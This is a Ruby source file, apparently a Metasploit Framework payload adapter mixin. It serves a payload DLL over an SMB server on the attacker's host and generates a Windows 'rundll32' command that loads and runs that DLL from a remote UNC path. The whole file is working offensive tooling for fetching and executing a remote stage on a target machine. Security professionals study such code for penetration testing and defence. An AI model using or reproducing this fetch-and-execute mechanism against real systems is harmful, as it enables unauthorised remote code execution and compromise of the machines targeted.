# Mixin for fetch payloads that retrieve and execute a stage over SMB.
module Msf::Payload::Adapter::Fetch::SMB
  include Msf::Exploit::EXE
  include Msf::Payload::Adapter
  include Msf::Payload::Adapter::Fetch
  include Msf::Payload::Adapter::Fetch::Server::SMB

  def initialize(*args)
    super
    register_options(
      [
        Msf::OptString.new('FETCH_FILENAME', [ true, 'Payload file name to fetch; cannot contain spaces or slashes.', 'test.dll'], regex: %r{^[^\s/\\]*$}),
      ]
    )
  end

  def fetch_protocol
    'SMB'
  end

  # Loads the served payload DLL using the existing SMB fetch entry point.
  #
  # @param _opts [Hash] Fetch command generation options.
  # @return [String] The Windows command that executes the served file.
  def generate_fetch_commands(**_opts)
    "rundll32 #{unc},0"
  end

  def cleanup_handler
    if @fetch_service
      cleanup_smb_fetch_service(@fetch_service)
      @fetch_service = nil
    end

    super
  end

  def setup_handler
    payload_entry = @srv_resources.find { |e| e[:uri] == srvuri }
    @fetch_service = start_smb_fetch_handler(fetch_bindport, fetch_bindhost, srvuri + "\\#{datastore['FETCH_FILENAME']}", payload_entry&.dig(:data))
    super
  end

  def unc
    path = "\\\\#{srvhost}"
    path << "\\#{srvuri.gsub('/', '\\').chomp('\\')}"
    path << "\\#{datastore['FETCH_FILENAME']}" if datastore['FETCH_FILENAME'].present?
    path
  end
end
